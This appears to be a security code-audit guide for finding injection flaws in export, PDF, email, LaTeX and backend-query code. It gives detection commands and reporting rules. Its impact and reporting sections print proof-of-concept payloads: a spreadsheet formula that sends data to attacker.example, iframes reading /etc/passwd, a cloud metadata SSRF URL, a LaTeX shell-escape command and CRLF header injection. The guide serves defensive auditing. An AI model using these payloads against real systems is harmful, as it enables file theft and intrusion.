# Output Generation Injection Audit (code-detectable — SAST-EXT-16)

**Classes:** CWE-1236 (CSV / formula injection), CWE-918 + CWE-73 + CWE-79 (server-side HTML→PDF / headless browser SSRF, local file read, injection), CWE-93 / CWE-150 (email header / SMTP injection), CWE-94 (LaTeX / document template injection), CWE-235 (HTTP parameter pollution in server-to-server calls).
**When:** Repo generates exports, PDFs/screenshots, emails, or documents, or forwards request parameters to backend services. **Runs regardless of active language pack** — these sinks are not in the L01–L35 pack tables, so do not skip them because a JS/Python/Java pack is active.

**Strict zero-FP rule:** Apply **CSV-ADJ-01**, **RENDER-ADJ-01**, **MAIL-ADJ-01**, **HPP-ADJ-01** (`precision-false-positive-adjudication.md`).

---

## O1 — CSV / spreadsheet formula injection

| Vulnerable | Safe |
|------------|------|
| User-controlled cell values written via `csv-writer`, `json2csv`, `papaparse.unparse`, `fast-csv`, `exceljs`, `xlsx`/SheetJS, Python `csv.writer`/`pandas.to_csv`/`openpyxl`, Java OpenCSV/Apache POI/`CSVPrinter`, string-joined `','` rows — without escaping cells starting with `=`, `+`, `-`, `@`, `\t`, `\r` | Prefix `'` (or tab) on cells starting with those characters; write numeric cells as numbers; POI `setCellValue(String)` with `CellType.STRING` and no `setCellFormula` |

**G4 requirement:** the export is downloaded and opened by a **different, more privileged** user (admin/agent/finance export of customer-provided data). Self-export of one's own data = Appendix A.
**Severity:** Medium (data exfil via `HYPERLINK`/DDE on Excel with warnings); Low when only the user's own data.

## O2 — HTML→PDF / headless browser rendering

| Vulnerable | Safe |
|------------|------|
| `page.goto(userUrl)` / `page.setContent(userHtml)` (Puppeteer, Playwright), `wkhtmltopdf`/`pdfkit` (Python) / `html-pdf` / `WeasyPrint` / `xhtml2pdf` / `dompdf` / `mPDF` / Flying Saucer / iText `HtmlConverter` / Chrome `--print-to-pdf` rendering HTML that includes **unescaped user input** | Escape user data in the template; disable JS (`page.setJavaScriptEnabled(false)`); block non-allow-listed requests via `page.setRequestInterception`; WeasyPrint `url_fetcher` allow-list; wkhtmltopdf `--disable-local-file-access --disable-javascript`; dompdf `isRemoteEnabled=false`, `chroot` |
| `page.evaluate(userString)` / `page.evaluate(\`...${user}...\`)` | Pass data as argument: `page.evaluate((x) => …, user)` |
| Screenshot/preview service fetching user URL | Full SSRF controls (SSRF-ADJ-01) |

**Impact:** `<iframe src="file:///etc/passwd">`, `<img src="http://169.254.169.254/latest/meta-data/">`, `<script>fetch('http://internal')</script>` rendered into a returned PDF → LFI/SSRF with output (High/Critical in cloud).

## O3 — Email header / content injection

| Vulnerable | Safe |
|------------|------|
| Raw SMTP / `sendmail` / PHP `mail($to, $subject, $msg, $headers)` / Python `smtplib.sendmail` with a hand-built message where user input (name, subject, reply-to) is concatenated into headers | `email.message.EmailMessage` / nodemailer / JavaMail setters with CR/LF rejected; validate address with library parser |
| `to`/`cc`/`bcc` taken from request on "share/invite/contact" endpoints without allow-list or ownership | Recipient from DB / authenticated user |
| User HTML inserted into HTML email templates unescaped (phishing from trusted domain, template injection if the template engine renders user strings — route to L02) | Escaped template variables |
| `sendmail` invoked via shell with user address (`-f`/`-X` option injection → file write) | `execFile` + address validation |

**Note:** modern nodemailer, Python `EmailMessage`, and JavaMail reject or encode CR/LF in headers — report header injection only for raw/hand-built messages or old APIs (MAIL-ADJ-01). Open-relay style abuse (arbitrary recipients from an unauthenticated endpoint) is reportable on its own.

## O4 — LaTeX / document template injection

`pdflatex`/`xelatex`/`lualatex`/`pandoc` invoked on a template containing user input without escaping `\ { } $ & # ^ _ % ~`, or without `-no-shell-escape` → `\input{/etc/passwd}`, `\write18{cmd}` (RCE when shell-escape enabled). Also `docxtpl`/`docx-templates`/`Carbone` with user-controlled template **source** (not data) → template code execution. Severity: High (file read) / Critical (`\write18` with `-shell-escape` or `shell_escape` default unrestricted).

## O5 — HTTP parameter pollution (server-side)

| Vulnerable | Safe |
|------------|------|
| Backend URL built by string concatenation of user input into a query string: `` `${BASE}/pay?amount=${amt}&user=${uid}` `` where `amt` may contain `&user=victim` / `&amount=1` | `URLSearchParams` / `requests(params=)` / `UriComponentsBuilder.queryParam` (encodes `&`, `=`) |
| Validation reads first value while business logic reads last (Express `req.query.x` becomes array with duplicates; Flask `request.args.get` first vs `getlist`; PHP last wins; Java `getParameter` first) — mixed across gateway → service | Reject arrays / duplicates in schema (`z.string()`), single parsing layer |
| Signature/HMAC computed over a different parameter set than the one forwarded | Sign the exact canonical forwarded string |

**G4 requirement:** the polluted parameter changes a security- or money-relevant value (amount, userId, role, redirect, signature scope).

---

## Detection

```bash
G='-g !node_modules/** -g !dist/** -g !build/** -g !vendor/**'
# O1 CSV/XLSX exports
rg -n "csv-writer|json2csv|papaparse|unparse\(|fast-csv|exceljs|xlsx|SheetJS|csv\.writer|to_csv|openpyxl|xlsxwriter|OpenCSV|CSVWriter|CSVPrinter|HSSF|XSSF|setCellFormula|text/csv|\.csv['\"]" -i $G
# O2 HTML→PDF / headless
rg -n "puppeteer|playwright|page\.(goto|setContent|evaluate|pdf|screenshot)|wkhtmltopdf|pdfkit|html-pdf|weasyprint|xhtml2pdf|dompdf|mpdf|HtmlConverter|ITextRenderer|print-to-pdf|isRemoteEnabled|disable-local-file-access" -i $G
# O3 email
rg -n "nodemailer|sendMail|sendmail|smtplib|EmailMessage|MimeMessage|JavaMail|mail\s*\(|PHPMailer|SwiftMailer|Reply-To|Bcc:|Cc:|\\\\r\\\\n" $G
# O4 LaTeX / doc templates
rg -n "pdflatex|xelatex|lualatex|pandoc|shell-escape|write18|docxtpl|docx-templates|carbone" -i $G
# O5 query-string concatenation to backends
rg -n "[?&][a-zA-Z_]+=\\\$\{|[?&][a-zA-Z_]+=['\"]\s*\+|f['\"][^'\"]*[?&]\w+=\{" $G
```

## G0–G5 gates

- **G0:** Attacker controls the cell / HTML fragment / header field / LaTeX input / query value (cite source).
- **G2:** No escaping/encoding/sandboxing on that exact path.
- **G3:** No library-level protection (encoding URL builders, header-safe mail APIs, renderer with JS + local file + network disabled).
- **G4:** Concrete outcome as stated per section (cross-user CSV, LFI/SSRF in rendered output, injected recipients/headers, LaTeX file read/RCE, amount/user override).

## FP traps

**CSV-ADJ-01:** values are numeric/enum/server-generated only; cells already prefixed/escaped; export only contains the requester's own data; output is consumed by a machine pipeline, not a spreadsheet.
**RENDER-ADJ-01:** template escapes all user fields (EJS `<%= %>`, Jinja autoescape, Thymeleaf `th:text`) **and** renderer cannot fetch attacker URLs; rendering of static/internal-only templates; client-side `window.print()` / jsPDF in the browser (no server SSRF).
**MAIL-ADJ-01:** high-level mailer API with header setters (CR/LF rejected); recipients fixed or the authenticated user's own address; subject/name sanitized.
**HPP-ADJ-01:** URL built with `URLSearchParams`/`params=`/`queryParam`/`encodeURIComponent`; value validated as number/UUID before concatenation; duplicate parameter only affects non-security display values.

## Reporting

- **ID:** `VULN-NNN`, CWE per section; one instance per generation call site.
- **Burp PoC:** O1 — request creating a record with `name: =HYPERLINK("https://attacker.example/?d="&A2,"x")` then the export request; O2 — field value `<iframe src="file:///etc/passwd" width=800 height=800>` on the PDF endpoint; O3 — `name: "x\r\nBcc: victim@example.com"` or extra `to`; O4 — `\input{/etc/passwd}`; O5 — `amount=1%26userId%3DVICTIM`.
